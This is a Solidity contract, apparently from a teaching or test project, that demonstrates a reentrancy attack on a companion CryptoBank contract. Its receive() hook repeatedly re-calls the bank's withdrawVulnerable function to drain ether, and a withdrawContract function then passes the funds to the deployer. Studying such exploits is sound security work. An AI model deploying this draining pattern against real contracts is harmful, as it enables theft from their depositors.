// SPDX-License-Identifier: MIT

pragma solidity 0.8.30;

import {CryptoBank} from "./CryptoBank.sol";

contract ReentrancyAttack {
    address bank;
    address deployer;

    modifier onlyDeployer(address user) {
        require(deployer == user, "Not deployer");
        _;
    }

    constructor(address _bank) {
        bank = _bank;
        deployer = msg.sender;
    }

    function depositBankVulnerable(bool _attack) external payable {
        uint256 _amountToDeposit = msg.value;
        CryptoBank(bank).deposit{value: _amountToDeposit}();
        if (_attack) {
            CryptoBank(bank).withdrawVulnerable();
        }
    }
    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            CryptoBank(bank).withdrawVulnerable();
        }
    }

    function withdrawContract() external {
        require(msg.sender == deployer, "Not deployer");
        (bool success, ) = msg.sender.call{value: address(this).balance}("");
        require(success, "Withdraw failed");
    }

}